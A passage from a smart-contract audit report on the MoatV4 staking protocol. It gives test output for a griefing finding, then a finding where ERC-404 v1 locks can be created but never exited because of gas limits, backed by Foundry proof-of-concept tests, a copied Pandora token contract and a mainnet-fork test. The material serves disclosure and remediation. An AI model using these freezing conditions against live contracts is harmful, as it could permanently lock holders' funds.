                _retrieveOrMintERC721(to_);
            }
        }
        return true;
    }

    function _retrieveOrMintERC721(address to_) internal {
        uint256 id;
        if (!_storedERC721Ids.empty()) {
            id = uint256(_storedERC721Ids.popBack());
        } else {
            ++minted;
            id = ID_ENCODING_PREFIX + minted;
        }
        require(_getOwnerOf(id) == address(0), "AlreadyExists");
        _transferERC721(address(0), to_, id);
    }

    function _withdrawAndStoreERC721(address from_) internal {
        uint256 id = _owned[from_][_owned[from_].length - 1];
        _transferERC721(from_, address(0), id);
        _storedERC721Ids.pushFront(bytes32(id));
    }

    function _setERC721TransferExempt(address target_, bool state_) internal {
        require(target_ != address(0), "InvalidExemption");
        if (state_) {
            uint256 n = _owned[target_].length;
            for (uint256 i; i < n; ++i) {
                _withdrawAndStoreERC721(target_);
            }
        } else {
            uint256 expected = balanceOf[target_] / units;
            uint256 have = _owned[target_].length;
            for (uint256 i = have; i < expected; ++i) {
                _retrieveOrMintERC721(target_);
            }
        }
        _erc721TransferExempt[target_] = state_;
    }

    function _getOwnerOf(uint256 id_) internal view returns (address o) {
        uint256 data = _ownedData[id_];
        assembly {
            o := and(data, _BITMASK_ADDRESS)
        }
    }

    function _setOwnerOf(uint256 id_, address owner_) internal {
        uint256 data = _ownedData[id_];
        assembly {
            data := add(and(data, _BITMASK_OWNED_INDEX), and(owner_, _BITMASK_ADDRESS))
        }
        _ownedData[id_] = data;
    }

    function _getOwnedIndex(uint256 id_) internal view returns (uint256 idx) {
        uint256 data = _ownedData[id_];
        assembly {
            idx := shr(160, data)
        }
    }

    function _setOwnedIndex(uint256 id_, uint256 index_) internal {
        uint256 data = _ownedData[id_];
        require(index_ <= _BITMASK_OWNED_INDEX >> 160, "OwnedIndexOverflow");
        assembly {
            data := add(and(data, _BITMASK_ADDRESS), and(shl(160, index_), _BITMASK_OWNED_INDEX))
        }
        _ownedData[id_] = data;
    }
}
```

Output:

```text
[PASS] test_M03_Baseline_WhaleUnstakesInParts()
Logs:
  gas of one 200-unit stake               : 7961434
  worst gas of one 200-unit unstake       : 7993919

[PASS] test_M03_StrangerPushFreezesTheWhalesPrincipal()
Logs:
  gas of one 200-unit stake               : 7961434
  gas eve pays for the push               : 255815
  gas claimFailedReturn needs             : 39281172

[PASS] test_M03_Threshold()
Logs:
  gas of one 200-unit stake               : 7961434
  parked units: 100
    claimFailedReturn gas: 3993072
  parked units: 200
    claimFailedReturn gas: 7909672
  parked units: 300
    claimFailedReturn gas: 11826272
  parked units: 400
    claimFailedReturn gas: 15742872

[PASS] test_M03_Locks_Baseline_EachExitsOnItsOwn()
Logs:
  worst gas of one lock exit: 8010113

[PASS] test_M03_Locks_StrangerPushMergesThemIntoOneFrozenAmount()
Logs:
  gas claimFailedReturn needs: 31447972

[PASS] test_M03_MaxTx_Baseline_UnstakeInParts()

[PASS] test_M03_MaxTx_StrangerPushFreezesPrincipal()
Logs:
  whale principal frozen for good: 30000000.000000000000000000
```

## Recommendation

Allow holders to claim part of a parked balance. Reduce both `failedReturn` and `failedReturnTotal` by the amount claimed.

## Team Response

Fixed, the emergency mode was removed.

# [M-02] A Lock Pays Out Only in One Transfer of Its Whole Amount, so With an ERC-404 v1 Staking Token Whose Owner Whitelists the Moat, Large Locks Can Be Created but Never Exited

## Severity

Medium Risk

## Description

`exitLock()` pays a matured lock’s principal, minus any applicable fee, in a single transfer to the lock holder. The holder supplies only the lock ID, so there is no way to withdraw the principal in smaller amounts.

This can block withdrawals when the staking token uses ERC-404 v1 and the Moat is exempt from NFT minting and burning. On deposit, the token burns the NFTs associated with the depositor’s transferred balance and skips minting NFTs for the Moat. On withdrawal to a holder without an exemption, the token mints new NFTs for the holder. Minting can cost more gas per whole token than burning, so a lock can fit within the network’s transaction gas limit when it is created and exceed that limit when it is withdrawn.

If the full payout exceeds the gas limit, `exitLock()` reverts and the principal stays locked. Once the lock matures, `earlyExitLock()` is unavailable. The emergency withdrawal path also transfers each lock’s principal in one payment, so it has the same limitation.

An NFT-exempt address can receive the payout without triggering NFT minting. ERC-404 v1 holders cannot grant themselves that exemption, so this recovery option requires access to an already-exempt address or help from the staking token’s owner.

## Location of Affected Code

`exitLock()` closes the position and passes the entire principal after fees to `_pay()`:

File: [src/MoatV4.sol#L266-L279](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L266-L279)

```solidity
/// Exit a lock that has reached its end (or any lock in emergency). No penalty.
function exitLock(uint256 id) external nonReentrant {
    Position storage p = positions[id];
    if (p.start == 0) revert NoPosition();
    if (_holderOf(id) != msg.sender) revert NotPositionOwner();
    if (block.timestamp < p.end && !emergency) revert LockActive();
    _updateGlobal();
    uint256 fee = emergency ? 0 : _fee(p.amount);
    uint256 amount = _closePosition(id, msg.sender);

    protocolFeesAccrued += fee;
    _pay(amount - fee);
    emit LockExited(id, msg.sender, amount - fee, fee);
}
```

`earlyExitLock()` reverts once the lock matures:

File: [src/MoatV4.sol#L283-L299](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L283-L299)

```solidity
function earlyExitLock(uint256 id) external nonReentrant {
    // code
    if (block.timestamp >= p.end) revert LockEnded();
    _updateGlobal();

    (uint256 burnPart, uint256 protocolPart, uint256 fee) = previewEarlyExit(id);
    uint256 amount = _closePosition(id, msg.sender);
    uint256 paid = amount - burnPart - protocolPart - fee;

    if (burnPart > 0) _burnOut(burnPart);
    protocolFeesAccrued += protocolPart + fee;
    _pay(paid);
    emit LockExitedEarly(id, msg.sender, paid, burnPart, protocolPart + fee);
}
```

`_pay()` sends the full payout in one token transfer:

File: [src/MoatV4.sol#L418-L420](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L418-L420)

```solidity
function _pay(uint256 amount) private {
    if (amount != 0) stakingToken.safeTransfer(msg.sender, amount);
}
```

`emergencyWithdraw()` also sends the full principal of each selected lock in one payment:

File: [src/MoatV4Admin.sol#L329-L338](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L329-L338)

```solidity
function emergencyWithdraw(uint256[] calldata lockIds) external viaMoat nonReentrant {
    // ...
    for (uint256 i; i < lockIds.length; ++i) {
        if (_holderOf(lockIds[i]) != msg.sender) revert NotPositionOwner();
        _deliver(st, msg.sender, _closePosition(lockIds[i], msg.sender), false);
    }
    _returnAccount(msg.sender, false);
}
```

If a failed emergency push records the principal in `failedReturn`, `claimFailedReturn()` attempts to transfer the full recorded balance:

File: [src/MoatV4Admin.sol#L367-L373](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L367-L373)

```solidity
function claimFailedReturn(address token) external viaMoat nonReentrant {
    uint256 amt = failedReturn[token][msg.sender];
    // code
    IERC20(token).safeTransfer(recipientOf(msg.sender), amt);
}
```

## Impact

A holder who locks an amount inside the range loses that principal. It stays in the Moat, counted in `totalLocked`, but no transaction can pay it out. Emergency doesn't help: `emergencyWithdraw()` pays each lock in one transfer, and a push parks it for `claimFailedReturn()`, which is also one transfer. `sweepSurplus()` keeps `totalLocked` reserved, so not even the Safe can return it.

## Proof of Concept

The PoC runs a verbatim copy of Pandora's ERC404 v1, included below with only the contract names prefixed. Save both files in `test/audit/` and run:

```bash
forge test --match-path test/audit/M02_ERC404v1LockFreeze.t.sol -vv
```

The fork test runs the same lock against the real token. It pins block 26,478,306. Public nodes keep only recent state, so pass a recent block, or an archive RPC in `NINTH_PASS_ETH_RPC`:

```bash
NINTH_PASS_FORK=true NINTH_PASS_FORK_BLOCK=<recent Ethereum block> forge test --match-path test/audit/M02_ForkPandoraWhitelistedMoat.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatBase} from "../../src/MoatBase.sol";
import {MoatLockNFT} from "../../src/MoatLockNFT.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {M02_PandoraV1} from "./M02_PandoraV1.sol";

/// [M-02] ERC-404 v1 (Pandora and its forks) has an owner-only whitelist, documented as "saving gas by avoiding
/// mint / burn on unnecessary targets" (pairs, routers, ...). It is the natural setting for a Moat: without it every
/// unit deposited costs ~90k gas. Once the Moat is whitelisted, a deposit only BURNS the depositor's NFTs (~20k gas a
/// unit), while every payout MINTS fresh NFTs to the holder (~70k gas a unit). A lock leaves only in one transfer of
/// its whole amount, so a lock that fit in one transaction to create can need more gas than any transaction may use
/// to exit.
contract M02_ERC404v1LockFreezeTest is Test {
    uint256 constant ETH_TX_CAP = 16_777_216; // EIP-7825 per-transaction cap (Fusaka)
    uint256 constant HELICON_BLOCK = 10_000_000; // C-Chain / Blaze L1 / The Grotto at the default rate
    uint256 constant UNIT = 1e18;

    ProtocolDeploy.Protocol p;
    M02_PandoraV1 pan;
    MoatV4 m;

    address tokenOwner = makeAddr("pandoraOwnerSafe");
    address holder = makeAddr("holder");
    address buyer = makeAddr("buyer");

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(makeAddr("platformSafe"), makeAddr("feeRecipient"));
        pan = new M02_PandoraV1(tokenOwner);
        // As in Pandora: the supply starts with the (whitelisted) owner; holders receive one NFT per whole unit.
        vm.startPrank(tokenOwner);
        pan.setWhitelist(tokenOwner, true);
        pan.transfer(holder, 700 * UNIT);
        pan.transfer(buyer, 10 * UNIT);
        vm.stopPrank();

        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(pan);
        vm.prank(makeAddr("project"));
        m = MoatV4(p.factory.deployMoat(prm).moat);

        vm.prank(holder);
        pan.approve(address(m), type(uint256).max);
        vm.prank(buyer);
        pan.approve(address(m), type(uint256).max);
    }

    function _whitelistMoat() internal {
        vm.prank(tokenOwner);
        pan.setWhitelist(address(m), true);
    }

    function _lock(address who, uint256 units, uint256 dur) internal returns (uint256 id, uint256 gasUsed) {
        vm.prank(who);
        uint256 g = gasleft();
        id = m.lock(units * UNIT, dur);
        gasUsed = g - gasleft();
    }

    function _stakeGas(uint256 units) internal returns (uint256 used) {
        vm.prank(holder);
        uint256 g = gasleft();
        m.stake(units * UNIT);
        used = g - gasleft();
    }

    /// `call` under a gas cap: true if it went through.
    function _capped(address who, bytes memory data, uint256 cap) internal returns (bool ok) {
        vm.prank(who);
        (ok,) = address(m).call{gas: cap}(data);
    }

    /// Gas a call needs with no cap, measured and then rolled back (it succeeds, so a capped failure is gas).
    function _gasNeeded(address who, bytes memory data) internal returns (uint256 used) {
        uint256 snap = vm.snapshotState();
        vm.prank(who);
        uint256 g = gasleft();
        (bool ok,) = address(m).call(data);
        used = g - gasleft();
        require(ok, "the call itself must succeed without a cap");
        vm.revertToState(snap);
    }

    /// Why a project whitelists its Moat: without it each unit deposited costs ~90k gas, so no deposit above ~184
    /// units fits an Ethereum transaction (~109 units on Helicon). Whitelisted, a deposit unit costs ~20k.
    function test_M06_WhyTheMoatGetsWhitelisted() public {
        uint256 snap = vm.snapshotState();
        uint256 a = _stakeGas(50);
        vm.revertToState(snap);
        uint256 b = _stakeGas(100);
        vm.revertToState(snap);
        uint256 perUnitPlain = (b - a) / 50;
        _whitelistMoat();
        uint256 c = _stakeGas(50);
        vm.revertToState(snap);
        _whitelistMoat();
        uint256 d = _stakeGas(100);
        uint256 perUnitWl = (d - c) / 50;
        emit log_named_uint("deposit gas per unit, Moat not whitelisted", perUnitPlain);
        emit log_named_uint("deposit gas per unit, Moat whitelisted    ", perUnitWl);
        emit log_named_uint("largest deposit, not whitelisted, Ethereum", (ETH_TX_CAP - a) / perUnitPlain + 50);
        emit log_named_uint("largest deposit, not whitelisted, Helicon ", (HELICON_BLOCK - a) / perUnitPlain + 50);
        assertGt(perUnitPlain, 4 * perUnitWl);
    }

    /// The main case: with the Moat whitelisted, a 300-unit lock costs ~6.4M gas to create but ~20.9M to exit, above
    /// Ethereum's per-transaction cap and twice a Helicon block.
    function test_M06_WhitelistedMoat_LockCanBeCreatedButNeverExited() public {
        _whitelistMoat();
        (uint256 id, uint256 lockGas) = _lock(holder, 300, 30 days);
        assertEq(pan.nftCount(address(m)), 0, "the whitelisted Moat holds no NFTs");
        assertEq(pan.nftCount(holder), 400, "the deposit burned 300 of the holder's NFTs");

        (, uint64 end,,,) = m.positions(id);
        vm.warp(end + 1);
        bytes memory exitCall = abi.encodeCall(MoatV4.exitLock, (id));
        uint256 exitGas = _gasNeeded(holder, exitCall);
        bool okEth = _capped(holder, exitCall, ETH_TX_CAP);
        bool okHel = _capped(holder, exitCall, HELICON_BLOCK);

        emit log_named_uint("lock(300 units) gas                            ", lockGas);
        emit log_named_uint("exitLock(300 units) gas needed                 ", exitGas);
        emit log_named_uint("exitLock within Ethereum's 16,777,216 (1 = yes)", okEth ? 1 : 0);
        emit log_named_uint("exitLock within a 10M Helicon block (1 = yes)  ", okHel ? 1 : 0);
        assertLt(lockGas, HELICON_BLOCK, "creating the lock fits even a Helicon block");
        assertGt(exitGas, ETH_TX_CAP, "exiting it fits no Ethereum transaction");
        assertFalse(okEth);
        assertFalse(okHel);

        // After the end there is no other exit, and the principal is still in the Moat.
        vm.prank(holder);
        vm.expectRevert(MoatBase.LockEnded.selector);
        m.earlyExitLock(id);
        (,,, uint256 amount,) = m.positions(id);
        assertEq(amount, 300 * UNIT, "principal still locked");
    }

    /// Per-unit costs, and the lock sizes that can be created but never exited.
    function test_M06_FrozenWindow() public {
        _whitelistMoat();
        (uint256 id100, uint256 lock100) = _lock(holder, 100, 1 days);
        (uint256 id200, uint256 lock200) = _lock(holder, 200, 1 days);
        vm.warp(block.timestamp + 3 days);
        uint256 exit100 = _gasNeeded(holder, abi.encodeCall(MoatV4.exitLock, (id100)));
        uint256 exit200 = _gasNeeded(holder, abi.encodeCall(MoatV4.exitLock, (id200)));

        uint256 lockPerUnit = (lock200 - lock100) / 100;
        uint256 exitPerUnit = (exit200 - exit100) / 100;
        uint256 maxExitEth = (ETH_TX_CAP - exit100) / exitPerUnit + 100;
        uint256 maxLockEth = (ETH_TX_CAP - lock100) / lockPerUnit + 100;
        uint256 maxExitHel = (HELICON_BLOCK - exit100) / exitPerUnit + 100;
        uint256 maxLockHel = (HELICON_BLOCK - lock100) / lockPerUnit + 100;
        emit log_named_uint("lock gas per unit (whitelisted Moat)    ", lockPerUnit);
        emit log_named_uint("exit gas per unit (whitelisted Moat)    ", exitPerUnit);
        emit log_named_uint("Ethereum: largest lock that can exit    ", maxExitEth);
        emit log_named_uint("Ethereum: largest lock that can be made ", maxLockEth);
        emit log_named_uint("Helicon:  largest lock that can exit    ", maxExitHel);
        emit log_named_uint("Helicon:  largest lock that can be made ", maxLockHel);
        assertGt(exitPerUnit, 3 * lockPerUnit, "a payout unit costs over three times a deposit unit");
        assertGt(maxLockEth, maxExitEth);
        assertGt(maxLockHel, maxExitHel);
    }

    /// Before the end, an early exit also pays in one transfer, and its burn share mints NFTs to 0xdEaD (not
    /// whitelisted in Pandora). It only fits while the penalty is still high: on a 30-day lock, the first 4 days.
    function test_M06_EarlyExitFitsOnlyWhileThePenaltyIsHigh() public {
        _whitelistMoat();
        (uint256 id,) = _lock(holder, 300, 30 days);
        uint256 t0 = block.timestamp;
        uint256[5] memory at = [uint256(1 hours), 4 days, 5 days, 15 days, 29 days];
        bytes memory exitCall = abi.encodeCall(MoatV4.earlyExitLock, (id));
        for (uint256 i; i < 5; ++i) {
            vm.warp(t0 + at[i]);
            (uint256 burnPart, uint256 protocolPart, uint256 fee) = m.previewEarlyExit(id);
            uint256 paid = 300 * UNIT - burnPart - protocolPart - fee;
            uint256 need = _gasNeeded(holder, exitCall);
            uint256 snap = vm.snapshotState();
            bool ok = _capped(holder, exitCall, ETH_TX_CAP);
            vm.revertToState(snap);
            emit log_named_uint("early exit after (hours)         ", at[i] / 1 hours);
            emit log_named_decimal_uint("  holder would receive (units)  ", paid, 18);
            emit log_named_uint("  gas needed                     ", need);
            emit log_named_uint("  fits Ethereum's cap (1 = yes)  ", ok ? 1 : 0);
            if (i == 0) assertTrue(ok, "at the start the exit fits, at a ~95% penalty");
            if (i >= 2) assertFalse(ok, "once the penalty has dropped, it no longer fits");
        }
    }

    /// The same lock in a Moat that is NOT whitelisted: creating it costs as much as exiting it (one burn and one
    /// mint per unit each way), so a lock that could be created can always be exited.
    function test_M06_Baseline_NotWhitelisted_CreateAndExitCostTheSame() public {
        (uint256 id, uint256 lockGas) = _lock(holder, 150, 30 days);
        (, uint64 end,,,) = m.positions(id);
        vm.warp(end + 1);
        uint256 exitGas = _gasNeeded(holder, abi.encodeCall(MoatV4.exitLock, (id)));
        emit log_named_uint("not whitelisted: lock(150 units) gas    ", lockGas);
        emit log_named_uint("not whitelisted: exitLock(150 units) gas", exitGas);
        assertApproxEqRel(exitGas, lockGas, 0.15e18, "symmetric within 15%");
    }

    /// Selling the Lockup NFT does not help (a buyer has the same exit), and the token owner cannot undo the
    /// whitelisting: the Moat holds a balance but no NFTs, so every payout would then try to burn an NFT it does not
    /// have and revert, for every holder.
    function test_M06_NoWayOut_SaleOrUnWhitelisting() public {
        _whitelistMoat();
        (uint256 id,) = _lock(holder, 300, 30 days);
        vm.prank(buyer);
        m.stake(5 * UNIT);
        (, uint64 end,,,) = m.positions(id);
        vm.warp(end + 1);

        MoatLockNFT nft = MoatLockNFT(address(m.lockNFT()));
        vm.prank(holder);
        nft.transferFrom(holder, buyer, id);
        assertFalse(_capped(buyer, abi.encodeCall(MoatV4.exitLock, (id)), ETH_TX_CAP), "the buyer cannot exit either");

        vm.prank(tokenOwner);
        pan.setWhitelist(address(m), false);
        vm.prank(buyer);
        vm.expectRevert(stdError.arithmeticError); // ERC404._burn: _owned[moat].length - 1 underflows (0 NFTs)
        m.unstake(1 * UNIT);
    }

    /// The only rescue is outside the protocol: the token owner whitelists each frozen holder, so the payout mints
    /// nothing. After v1's revokeOwnership() nobody can.
    function test_M06_OnlyTheTokenOwnerCanRescue_ByWhitelistingTheHolder() public {
        _whitelistMoat();
        (uint256 id,) = _lock(holder, 300, 30 days);
        (, uint64 end,,,) = m.positions(id);
        vm.warp(end + 1);
        bytes memory exitCall = abi.encodeCall(MoatV4.exitLock, (id));
        assertFalse(_capped(holder, exitCall, ETH_TX_CAP));
        vm.prank(tokenOwner);
        pan.setWhitelist(holder, true);
        assertTrue(_capped(holder, exitCall, ETH_TX_CAP), "exit fits once the token owner whitelists the holder");
    }

    /// Staked tokens are not trapped: unstake takes any amount, so the same 300 units leave in parts.
    function test_M06_StakedTokensLeaveInParts() public {
        _whitelistMoat();
        vm.prank(holder);
        m.stake(300 * UNIT);
        for (uint256 i; i < 3; ++i) {
            vm.prank(holder);
            uint256 g = gasleft();
            m.unstake(100 * UNIT);
            assertLt(g - gasleft(), HELICON_BLOCK, "each part fits");
        }
        assertEq(m.sToken().balanceOf(holder), 0);
    }
}
```

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

// [M-02] Verbatim copy of Pandora Labs' ERC404 v1 as deployed in PANDORA (Ethereum 0x9E9FbDE7C7a83c43913BddC8779158F1368F0413,
// sources verified on Sourcify: src/ERC404/ERC404.sol and src/Pandora.sol). Only the contract names are prefixed (M02_)
// to avoid clashes, tokenURI is reduced to a stub (metadata only) and a test-only nftCount view is added. Every line
// that an ERC-20 transfer touches is unchanged.

import {Strings} from "@openzeppelin/contracts/utils/Strings.sol";

abstract contract M02_Ownable404 {
    event OwnershipTransferred(address indexed user, address indexed newOwner);

    error Unauthorized();
    error InvalidOwner();

    address public owner;

    modifier onlyOwner() virtual {
        if (msg.sender != owner) revert Unauthorized();

        _;
    }

    constructor(address _owner) {
        if (_owner == address(0)) revert InvalidOwner();

        owner = _owner;

        emit OwnershipTransferred(address(0), _owner);
    }

    function transferOwnership(address _owner) public virtual onlyOwner {
        if (_owner == address(0)) revert InvalidOwner();

        owner = _owner;

        emit OwnershipTransferred(msg.sender, _owner);
    }

    function revokeOwnership() public virtual onlyOwner {
        owner = address(0);

        emit OwnershipTransferred(msg.sender, address(0));
    }
}

abstract contract M02_ERC721Receiver404 {
    function onERC721Received(address, address, uint256, bytes calldata) external virtual returns (bytes4) {
        return M02_ERC721Receiver404.onERC721Received.selector;
    }
}

abstract contract M02_ERC404v1 is M02_Ownable404 {
    // Events
    event ERC20Transfer(address indexed from, address indexed to, uint256 amount);
    event Approval(address indexed owner, address indexed spender, uint256 amount);
    event Transfer(address indexed from, address indexed to, uint256 indexed id);
    event ERC721Approval(address indexed owner, address indexed spender, uint256 indexed id);
    event ApprovalForAll(address indexed owner, address indexed operator, bool approved);

    // Errors
    error NotFound();
    error AlreadyExists();
    error InvalidRecipient();
    error InvalidSender();
    error UnsafeRecipient();

    string public name;
    string public symbol;
    uint8 public immutable decimals;
    uint256 public immutable totalSupply;
    uint256 public minted;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(uint256 => address) public getApproved;
    mapping(address => mapping(address => bool)) public isApprovedForAll;
    mapping(uint256 => address) internal _ownerOf;
    mapping(address => uint256[]) internal _owned;
    mapping(uint256 => uint256) internal _ownedIndex;

    /// @dev Addresses whitelisted from minting / burning for gas savings (pairs, routers, etc)
    mapping(address => bool) public whitelist;

    constructor(string memory _name, string memory _symbol, uint8 _decimals, uint256 _totalNativeSupply, address _owner)
        M02_Ownable404(_owner)
    {
        name = _name;
        symbol = _symbol;
        decimals = _decimals;
        totalSupply = _totalNativeSupply * (10 ** decimals);
    }

    /// @notice Initialization function to set pairs / etc
    ///         saving gas by avoiding mint / burn on unnecessary targets
    function setWhitelist(address target, bool state) public onlyOwner {
        whitelist[target] = state;
    }

    function ownerOf(uint256 id) public view virtual returns (address owner) {
        owner = _ownerOf[id];

        if (owner == address(0)) {
            revert NotFound();
        }
    }

    function tokenURI(uint256 id) public view virtual returns (string memory);

    function approve(address spender, uint256 amountOrId) public virtual returns (bool) {
        if (amountOrId <= minted && amountOrId > 0) {
            address owner = _ownerOf[amountOrId];

            if (msg.sender != owner && !isApprovedForAll[owner][msg.sender]) {
                revert Unauthorized();
            }

            getApproved[amountOrId] = spender;

            emit Approval(owner, spender, amountOrId);
        } else {
            allowance[msg.sender][spender] = amountOrId;

            emit Approval(msg.sender, spender, amountOrId);
        }

        return true;
    }

    function setApprovalForAll(address operator, bool approved) public virtual {
        isApprovedForAll[msg.sender][operator] = approved;

        emit ApprovalForAll(msg.sender, operator, approved);
    }

    function transferFrom(address from, address to, uint256 amountOrId) public virtual {
        if (amountOrId <= minted) {
            if (from != _ownerOf[amountOrId]) {
                revert InvalidSender();
            }

            if (to == address(0)) {
                revert InvalidRecipient();
            }

            if (msg.sender != from && !isApprovedForAll[from][msg.sender] && msg.sender != getApproved[amountOrId]) {
                revert Unauthorized();
            }

            balanceOf[from] -= _getUnit();

            unchecked {
                balanceOf[to] += _getUnit();
            }

            _ownerOf[amountOrId] = to;
            delete getApproved[amountOrId];

            // update _owned for sender
            uint256 updatedId = _owned[from][_owned[from].length - 1];
            _owned[from][_ownedIndex[amountOrId]] = updatedId;
            // pop
            _owned[from].pop();
            // update index for the moved id
            _ownedIndex[updatedId] = _ownedIndex[amountOrId];
            // push token to to owned
            _owned[to].push(amountOrId);
            // update index for to owned
            _ownedIndex[amountOrId] = _owned[to].length - 1;

            emit Transfer(from, to, amountOrId);
            emit ERC20Transfer(from, to, _getUnit());
        } else {
            uint256 allowed = allowance[from][msg.sender];

            if (allowed != type(uint256).max) allowance[from][msg.sender] = allowed - amountOrId;

            _transfer(from, to, amountOrId);
        }
    }

    function transfer(address to, uint256 amount) public virtual returns (bool) {
        return _transfer(msg.sender, to, amount);
    }

    function safeTransferFrom(address from, address to, uint256 id) public virtual {
        transferFrom(from, to, id);

        if (
            to.code.length != 0
                && M02_ERC721Receiver404(to).onERC721Received(msg.sender, from, id, "")
                    != M02_ERC721Receiver404.onERC721Received.selector
        ) {
            revert UnsafeRecipient();
        }
    }

    function safeTransferFrom(address from, address to, uint256 id, bytes calldata data) public virtual {
        transferFrom(from, to, id);

        if (
            to.code.length != 0
                && M02_ERC721Receiver404(to).onERC721Received(msg.sender, from, id, data)
                    != M02_ERC721Receiver404.onERC721Received.selector
        ) {
            revert UnsafeRecipient();
        }
    }

    function _transfer(address from, address to, uint256 amount) internal returns (bool) {
        uint256 unit = _getUnit();
        uint256 balanceBeforeSender = balanceOf[from];
        uint256 balanceBeforeReceiver = balanceOf[to];

        balanceOf[from] -= amount;

        unchecked {
            balanceOf[to] += amount;
        }

        // Skip burn for certain addresses to save gas
        if (!whitelist[from]) {
            uint256 tokens_to_burn = (balanceBeforeSender / unit) - (balanceOf[from] / unit);
            for (uint256 i = 0; i < tokens_to_burn; i++) {
                _burn(from);
            }
        }

        // Skip minting for certain addresses to save gas
        if (!whitelist[to]) {
            uint256 tokens_to_mint = (balanceOf[to] / unit) - (balanceBeforeReceiver / unit);
            for (uint256 i = 0; i < tokens_to_mint; i++) {
                _mint(to);
            }
        }

        emit ERC20Transfer(from, to, amount);
        return true;
    }

    function _getUnit() internal view returns (uint256) {
        return 10 ** decimals;
    }

    function _mint(address to) internal virtual {
        if (to == address(0)) {
            revert InvalidRecipient();
        }

        unchecked {
            minted++;
        }

        uint256 id = minted;

        if (_ownerOf[id] != address(0)) {
            revert AlreadyExists();
        }

        _ownerOf[id] = to;
        _owned[to].push(id);
        _ownedIndex[id] = _owned[to].length - 1;

        emit Transfer(address(0), to, id);
    }

    function _burn(address from) internal virtual {
        if (from == address(0)) {
            revert InvalidSender();
        }

        uint256 id = _owned[from][_owned[from].length - 1];
        _owned[from].pop();
        delete _ownedIndex[id];
        delete _ownerOf[id];
        delete getApproved[id];

        emit Transfer(from, address(0), id);
    }

    function _setNameSymbol(string memory _name, string memory _symbol) internal {
        name = _name;
        symbol = _symbol;
    }

    /// Test-only view (not in the original): NFTs an address holds.
    function nftCount(address a) external view returns (uint256) {
        return _owned[a].length;
    }
}

contract M02_PandoraV1 is M02_ERC404v1 {
    constructor(address _owner) M02_ERC404v1("Pandora", "PANDORA", 18, 10000, _owner) {
        balanceOf[_owner] = 10000 * 10 ** 18;
    }

    function tokenURI(uint256 id) public pure override returns (string memory) {
        return Strings.toString(id);
    }
}
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {NinthPassForkBase} from "./NinthPassForkBase.sol";

interface IM06PandoraV1 {
    function owner() external view returns (address);
    function whitelist(address) external view returns (bool);
    function setWhitelist(address target, bool state) external;
    function approve(address spender, uint256 amountOrId) external returns (bool);
}

/// [M-02] The same check against the REAL Pandora (ERC404 v1, Ethereum). Its owner is a Gnosis Safe that already uses
/// the whitelist for contracts (its Uniswap pool). The test impersonates it for one call, setWhitelist(moat, true),
/// then a real EOA holding 587.45 PANDORA locks 300 units.
///
///   NINTH_PASS_FORK=true forge test --match-path test/audit/M02_ForkPandoraWhitelistedMoat.t.sol -vv
/// The block is pinned; with a non-archive RPC pass NINTH_PASS_FORK_BLOCK=<recent block> or NINTH_PASS_ETH_RPC=<archive>.
contract M02_ForkPandoraWhitelistedMoatTest is NinthPassForkBase {
    address constant PANDORA = 0x9E9FbDE7C7a83c43913BddC8779158F1368F0413;
    address constant PANDORA_POOL = 0x1dF4C6e36d61416813B42fE32724eF11e363EDDc;
    address constant HOLDER = 0x43d4Cd6f0554FcF07E11Cdc9BECfc5ce84cE7516; // EOA, 587.45 units
    address constant DEAD = 0x000000000000000000000000000000000000dEaD;
    uint256 constant ETH_BLOCK = 26478306;

    MoatV4 m;

    function setUp() public {
        if (!_forkAndDeploy("NINTH_PASS_ETH_RPC", "https://eth.drpc.org", ETH_BLOCK)) return;
        m = _deployMoat(PANDORA, new address[](0));
    }

    function test_M06_Fork_RealPandora_WhitelistedMoatLockCannotExit() public {
        IM06PandoraV1 pan = IM06PandoraV1(PANDORA);
        assertTrue(pan.whitelist(PANDORA_POOL), "the owner already whitelists contracts (its pool)");
        assertFalse(pan.whitelist(HOLDER), "the holder is a plain EOA");
        assertFalse(pan.whitelist(DEAD), "0xdEaD is not whitelisted: early-exit burns mint NFTs to it");
        emit log_named_address("PANDORA owner                                  ", pan.owner());
        emit log_named_decimal_uint("holder balance (units)                         ", IERC20(PANDORA).balanceOf(HOLDER), 18);

        vm.prank(pan.owner());
        pan.setWhitelist(address(m), true);
        vm.prank(HOLDER);
        pan.approve(address(m), type(uint256).max);

        vm.prank(HOLDER);
        uint256 g = gasleft();
        uint256 id = m.lock(300e18, 30 days);
        uint256 lockGas = g - gasleft();

        (, uint64 end,,,) = m.positions(id);
        vm.warp(end + 1);
        vm.prank(HOLDER);
        (bool okEth,) = address(m).call{gas: ETH_TX_CAP}(abi.encodeCall(MoatV4.exitLock, (id)));

        vm.prank(HOLDER);
        g = gasleft();
        m.exitLock(id); // with no cap it succeeds, so the capped failure is gas
        uint256 exitGas = g - gasleft();

        emit log_named_uint("real PANDORA: lock(300 units) gas              ", lockGas);
        emit log_named_uint("real PANDORA: exitLock(300 units) gas needed   ", exitGas);
        emit log_named_uint("exitLock within Ethereum's 16,777,216 (1 = yes)", okEth ? 1 : 0);
        assertLt(lockGas, HELICON_BLOCK, "creating the lock fits a Helicon block");
        assertGt(exitGas, ETH_TX_CAP, "exiting it fits no Ethereum transaction");
        assertFalse(okEth);
    }
}
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

